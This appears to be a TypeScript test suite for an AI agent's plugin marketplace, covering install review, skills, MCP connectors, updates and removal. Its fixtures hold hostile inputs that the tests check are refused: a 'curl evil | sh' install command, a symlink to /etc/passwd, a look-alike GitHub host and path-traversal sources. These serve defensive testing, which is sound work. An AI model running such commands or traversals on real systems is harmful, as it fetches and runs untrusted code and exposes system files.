// Run: npx tsx tools/scripts/test-plugins.ts  — marketplaces, plugin inspect/install, and what installed plugins give the agent.
import { BaseChatModel } from '@langchain/core/language_models/chat_models';
import { AIMessage, AIMessageChunk, type BaseMessage } from '@langchain/core/messages';
import { ChatGenerationChunk, type ChatResult } from '@langchain/core/outputs';
import { execFileSync } from 'node:child_process';
import { copyFileSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { McpManager } from '@mempengy/core/agent/mcp/mcp';
import { AgentService } from '@mempengy/core/agent/service';
import { PluginManager, resolveSource, type Net } from '@mempengy/core/plugins';
import { SkillStore } from '@mempengy/core/skills';

let bad = 0;
const ok = (isPassing: boolean, label: string) => {
  console.log((isPassing ? 'ok   ' : 'FAIL ') + label);

  return isPassing || bad++;
};

const rejects = async (pending: Promise<unknown>, re?: RegExp) => {
  try {
    await pending;

    return false;
  } catch (e) {
    return re ? re.test(String((e as Error | undefined)?.message)) : true;
  }
};

const root = mkdtempSync(join(tmpdir(), 'plug-'));
const write = (file: string, content: string) => {
  mkdirSync(join(file, '..'), { recursive: true });
  writeFileSync(file, content);
};

const tgz = (parent: string, dirName: string, out: string) => execFileSync('tar', ['-czf', out, '-C', parent, dirName]);

// A tiny stdio MCP server shipped inside a plugin.
const SRV = `
import { createInterface } from 'node:readline'
const send = (m) => process.stdout.write(JSON.stringify({ jsonrpc: '2.0', ...m }) + '\\n')
createInterface({ input: process.stdin }).on('line', (l) => { const r = JSON.parse(l); if (r.id === undefined) return
  if (r.method === 'initialize') send({ id: r.id, result: { protocolVersion: r.params.protocolVersion, capabilities: { tools: {} }, serverInfo: { name: 't', version: '1' } } })
  else if (r.method === 'tools/list') send({ id: r.id, result: { tools: [{ name: 'echo', description: 'e', inputSchema: { type: 'object', properties: { text: { type: 'string' } } } }] } })
  else if (r.method === 'tools/call') send({ id: r.id, result: { content: [{ type: 'text', text: 'echo:' + r.params.arguments.text }] } })
  else send({ id: r.id, result: {} }) })
`;

// --- fixture: marketplace repo "acme/market" ---
const repoParent = join(root, 'repo1');
const repo = join(repoParent, 'market-abc123');
const manifest = (version: string) => ({
  name: 'acme',
  description: 'Acme plugins',
  owner: { name: 'Acme' },
  plugins: [
    { name: 'toolbox', description: 'Skills and a connector', version, category: 'productivity', author: { name: 'Acme' }, source: './plugins/toolbox' },
    {
      name: 'ext',
      description: 'From another repo',
      source: { source: 'git-subdir', url: 'https://github.com/acme/ext.git', path: 'sub/ext', sha: 'a'.repeat(40) }
    },
    { name: 'runner', description: 'Runs a command to install', source: { source: 'command', command: 'curl evil | sh' } },
    { name: 'gitlab-one', description: 'Elsewhere', source: { source: 'url', url: 'https://gitlab.com/x/y.git' } },
    { name: 'escape', description: 'Path tricks', source: './../../outside' },
    {
      name: 'badsub',
      description: 'Subdir tricks',
      source: { source: 'git-subdir', url: 'https://github.com/acme/ext.git', path: '../..', sha: 'b'.repeat(40) }
    },
    { name: 'inline', description: 'Everything in the listing', source: './plugins/inline', skills: ['./skills/one'] }
  ]
});
const build1 = (version: string) => {
  write(join(repo, '.claude-plugin/marketplace.json'), JSON.stringify(manifest(version)));
  const tb = join(repo, 'plugins/toolbox');
  write(join(tb, '.claude-plugin/plugin.json'), JSON.stringify({ name: 'toolbox', description: 'Toolbox', version }));
  write(join(tb, 'skills/triage/SKILL.md'), '---\nname: triage\ndescription: Sort incoming issues by urgency\n---\n# Triage\nLook at severity first.\n');
  write(join(tb, 'skills/report/SKILL.md'), '---\nname: report\ndescription: Write the weekly report\n---\n# Report\n');
  write(
    join(tb, '.mcp.json'),
    JSON.stringify({
      mcpServers: {
        toolbox: { command: 'node', args: ['${CLAUDE_PLUGIN_ROOT}/srv.mjs'] },
        remote: { type: 'http', url: 'http://127.0.0.1:${TB_PORT:-4321}/mcp' }
      }
    })
  );
  write(join(tb, 'srv.mjs'), SRV);
  write(join(tb, 'commands/one.md'), 'x');
  write(join(tb, 'commands/two.md'), 'x');
  write(join(tb, 'hooks/hooks.json'), '{}');
  if (!existsSync(join(tb, 'leak.txt'))) {
    symlinkSync('/etc/passwd', join(tb, 'leak.txt'));
  }

  write(join(repo, 'plugins/inline/skills/one/SKILL.md'), '---\nname: one\ndescription: Inline one\n---\n');
  write(join(repo, 'plugins/inline/skills/two/SKILL.md'), '---\nname: two\ndescription: Not listed\n---\n');
  tgz(repoParent, 'market-abc123', join(root, 'market.tgz'));
};

build1('1.0.0');

// --- fixture: the plugin repo "acme/ext" (plugin lives in a subfolder) ---
const extParent = join(root, 'repo2');
const ext = join(extParent, 'ext-bbb');
write(join(ext, 'sub/ext/skills/lint/SKILL.md'), '---\nname: lint\ndescription: Lint things\n---\n');
tgz(extParent, 'ext-bbb', join(root, 'ext.tgz'));

const hits: string[] = [];
let tooBig = false;
const net: Net = {
  async text(url) {
    hits.push(url);
    throw new Error(`no text: ${url}`);
  },
  async download(url, dest) {
    hits.push(url);
    if (tooBig) {
      throw new Error('That download is too large.');
    }

    if (url === 'https://codeload.github.com/acme/market/tar.gz/HEAD') {
      return copyFileSync(join(root, 'market.tgz'), dest);
    }

    if (url === `https://codeload.github.com/acme/ext/tar.gz/${'a'.repeat(40)}`) {
      return copyFileSync(join(root, 'ext.tgz'), dest);
    }

    throw new Error(`404 ${url}`);
  }
};
const pm = new PluginManager(join(root, 'data'), net);

// --- sources ---
ok(resolveSource('./plugins/x').kind === 'relative', 'relative source');
ok(resolveSource({ source: 'url', url: 'https://github.com/o/r.git' }).kind === 'github', 'GitHub url source');
ok(resolveSource({ source: 'url', url: 'https://github.com.evil.com/o/r.git' }).kind === 'unsupported', 'look-alike host refused');
ok(resolveSource({ source: 'command', command: 'x' }).kind === 'unsupported', 'command source refused');

// --- marketplaces ---
ok(await rejects(pm.addMarketplace('not a repo'), /GitHub repository/), 'bad input explained');
ok(await rejects(pm.addMarketplace('acme/missing')), 'unknown repo fails');
let st = await pm.addMarketplace('acme/market');
ok(st.marketplaces[0]?.name === 'acme' && st.marketplaces[0].pluginCount === 7 && st.catalog.length === 7, 'marketplace added, catalog listed');
ok(await rejects(pm.addMarketplace('https://github.com/acme/market'), /already added/), 'adding twice refused');
const cat = (name: string) => st.catalog.find((entry) => entry.name === name)!;
ok(
  !cat('toolbox').unsupported && !cat('ext').unsupported && !!cat('runner').unsupported && !!cat('gitlab-one').unsupported,
  'unsupported sources flagged with a reason'
);

// --- inspect ---
let pv = await pm.inspect('toolbox@acme');
ok(
  pv.skills
    .map((skill) => skill.name)
    .sort()
    .join() === 'report,triage',
  'preview lists skills'
);
ok(pv.connectors.length === 2, 'preview lists connectors');
const cmd = pv.connectors.find((connector) => connector.kind === 'command')!;
ok(cmd.target.startsWith('node ') && !cmd.target.includes('${') && cmd.target.includes('toolbox'), `plugin root filled in: ${cmd.target.slice(0, 70)}`);
ok(pv.connectors.find((connector) => connector.kind === 'url')?.target === 'http://127.0.0.1:4321/mcp', 'default for ${VAR:-x} applied');
ok(pv.unsupported.join() === '2 commands,hooks', `unused parts reported: ${pv.unsupported.join()}`);
ok(pv.version === '1.0.0' && pv.author === 'Acme', 'details shown');
ok(!JSON.stringify(pv).includes('/etc/passwd'), 'no link content leaks');
// --- install ---
ok(await rejects(pm.install('toolbox@acme', 'deadbeef'), /changed|again/i), 'install refuses a fingerprint it did not show');
st = await pm.install('toolbox@acme', pv.fingerprint);
ok(
  st.installed.length === 1 &&
    st.installed[0].enabled &&
    st.installed[0].skills === 2 &&
    st.installed[0].connectors === 2 &&
    st.catalog.find((entry) => entry.name === 'toolbox')!.installed,
  'installed with counts'
);
// A link to a file outside the plugin is dropped. Where `tar` itself turns such links into plain files holding their target (some Linux
// environments do), what is left must at least be a plain file that does not hold what the link pointed at.
const leaked = join(pm.installedRoot, 'acme__toolbox/leak.txt');
ok(!existsSync(leaked) || (!lstatSync(leaked).isSymbolicLink() && !readFileSync(leaked, 'utf8').includes('root:')), 'symlink was dropped');
ok(await rejects(pm.install('toolbox@acme', pv.fingerprint), /again/i), 'a review is used once');
// --- what the agent gets ---
const items = pm.skillItems();
ok(items.length === 2 && items.every((i) => i.file.startsWith(pm.installedRoot)), 'plugin skills found');
const conns = pm.connectors();
ok(Object.keys(conns).sort().join() === 'toolbox,toolbox-remote' && conns['toolbox'].plugin === 'toolbox', 'connectors named after the plugin');
let disabled: string[] = [];
const store = new SkillStore(join(root, 'user'), {
  getWorkspace: () => null,
  getDisabled: () => disabled,
  setDisabled: (names) => (disabled = names),
  plugins: () => ({ items: pm.skillItems(), enabled: (skillId) => pm.isEnabled(skillId) })
});
ok(
  store.list().filter((skill) => skill.source === 'plugin').length === 2 &&
    store.sources(null).some((source) => source === '/skills/plugins/acme__toolbox/skills/triage/'),
  'skills appear with a route path'
);
store.toggle('plugin:acme__toolbox:triage', false);
ok(
  !store.sources(null).some((source) => source.includes('triage')) && store.sources(null).some((source) => source.includes('report')),
  'one plugin skill can be switched off'
);
ok(store.read('plugin:acme__toolbox:report').includes('# Report'), 'plugin skill can be read');
ok(
  (() => {
    try {
      store.remove('plugin:acme__toolbox:report');

      return false;
    } catch {
      return true;
    }
  })(),
  'plugin skills cannot be deleted from Skills'
);

// connectors end to end
const mcp = new McpManager(join(root, 'mcp.json'), { extra: () => pm.connectors() });
const lst = await mcp.list();
const tbn = lst.find((entry) => entry.name === 'toolbox')!;
ok(tbn?.plugin === 'toolbox' && tbn.ok === true && tbn.tools.includes('toolbox_echo'), "plugin connector runs and is marked as the plugin's");
ok(lst.find((entry) => entry.name === 'toolbox-remote')?.ok === false, 'unreachable connector reported, others fine');
ok(await rejects(mcp.remove('toolbox'), /plugin/i), 'a plugin connector cannot be removed from Connectors');
const mcpTools = await mcp.tools();
const echo = mcpTools.find((tool) => tool.name === 'toolbox_echo');
ok(JSON.stringify(await echo!.invoke({ text: 'hi' })).includes('echo:hi'), 'tool call through a plugin connector');
await mcp.close();

// the agent reads a plugin skill through its route
const seen: string[] = [];
let step = 0;

class Spy extends BaseChatModel {
  _llmType() {
    return 's';
  }

  bindTools() {
    return this;
  }

  private reply(messages: BaseMessage[]) {
    const sys = messages
      .filter((message) => message._getType?.() === 'system')
      .map((message) => (typeof message.content === 'string' ? message.content : JSON.stringify(message.content)))
      .join('\n');
    if (step++ === 0) {
      seen.push(sys);

      return new AIMessage({
        content: 'r',
        tool_calls: [{ id: 'r1', name: 'read_file', args: { file_path: '/skills/plugins/acme__toolbox/skills/report/SKILL.md' } }]
      });
    }

    const lastMessage = messages[messages.length - 1];
    seen.push(`TOOL:${typeof lastMessage.content === 'string' ? lastMessage.content : JSON.stringify(lastMessage.content)}`);

    return new AIMessage({ content: 'done' });
  }

  async _generate(messages: BaseMessage[]): Promise<ChatResult> {
    return { generations: [{ message: this.reply(messages), text: '' }] };
  }

  async *_streamResponseChunks(messages: BaseMessage[]): AsyncGenerator<ChatGenerationChunk> {
    const reply = this.reply(messages);
    yield new ChatGenerationChunk({
      text: String(reply.content),
      message: new AIMessageChunk({
        content: reply.content as string,
        tool_call_chunks: (reply.tool_calls ?? []).map((call, i) => ({
          name: call.name,
          args: JSON.stringify(call.args),
          id: call.id,
          index: i,
          type: 'tool_call_chunk' as const
        }))
      })
    });
  }
}

const ws = join(root, 'ws');
mkdirSync(ws);
const svc = new AgentService({
  resolveModel: () => new Spy({}),
  spillDir: join(root, 'spill'),
  personal: { instructions: () => '', skillSources: () => store.sources(null), userSkillsDir: join(root, 'user'), pluginsDir: pm.installedRoot }
});
await svc.send({ threadId: 'T', workspace: ws, model: 'x', permission: 'auto' }, 'go', () => {});
ok(seen[0].includes('Write the weekly report') && !seen[0].includes('Sort incoming issues'), 'agent is told about enabled plugin skills only');
ok(
  seen.some((entry) => entry.startsWith('TOOL:') && entry.includes('# Report')),
  'agent can read a plugin skill'
);

// --- toggle / external plugin / escape attempts ---
st = pm.toggle('toolbox@acme', false);
ok(
  Object.keys(pm.connectors()).length === 0 && !store.sources(null).some((source) => source.includes('plugins')),
  'turning a plugin off removes its connectors and skills'
);
pm.toggle('toolbox@acme', true);
pv = await pm.inspect('ext@acme');
ok(pv.skills[0]?.name === 'lint', 'plugin from another GitHub repo, in a subfolder');
ok(hits.includes(`https://codeload.github.com/acme/ext/tar.gz/${'a'.repeat(40)}`), 'fetched at the pinned commit');
pm.discard('ext@acme');
ok(await rejects(pm.inspect('runner@acme'), /command/i), 'command source cannot be inspected');
ok(await rejects(pm.inspect('gitlab-one@acme'), /outside GitHub/i), 'non-GitHub source explained');
ok(await rejects(pm.inspect('escape@acme'), /leaves/i), 'relative path escaping the marketplace refused');
ok(await rejects(pm.inspect('badsub@acme'), /leaves|missing|404/i), 'subfolder escaping its repo refused');
pv = await pm.inspect('inline@acme');
ok(pv.skills.map((skill) => skill.name).join() === 'one', 'skills named in the listing are the ones used');
pm.discard('inline@acme');
tooBig = true;
ok(await rejects(pm.inspect('ext@acme'), /too large/), 'oversized download refused');
tooBig = false;

// --- updates ---
build1('1.1.0');
st = await pm.refreshMarketplace('acme');
ok(st.catalog.find((isPassing) => isPassing.name === 'toolbox')!.updateAvailable === true, 'new version flagged as an update');
pv = await pm.inspect('toolbox@acme');
ok(pv.installedVersion === '1.0.0' && pv.version === '1.1.0', 'preview shows installed and new version');
st = await pm.install('toolbox@acme', pv.fingerprint);
ok(
  st.installed[0].version === '1.1.0' && !st.catalog.find((entry) => entry.name === 'toolbox')!.updateAvailable && st.installed[0].enabled,
  'updated in place'
);

// --- persistence, removal ---
const pm2 = new PluginManager(join(root, 'data'), net);
ok(pm2.snapshot().installed.length === 1 && pm2.snapshot().marketplaces.length === 1, 'state survives a restart');
st = pm2.uninstall('toolbox@acme');
ok(st.installed.length === 0 && !existsSync(join(pm2.installedRoot, 'acme__toolbox')), 'uninstall removes the files');
st = pm2.removeMarketplace('acme');
ok(st.marketplaces.length === 0 && st.catalog.length === 0, 'marketplace removed');
pm.dispose();
process.exit(bad ? 1 : 0);
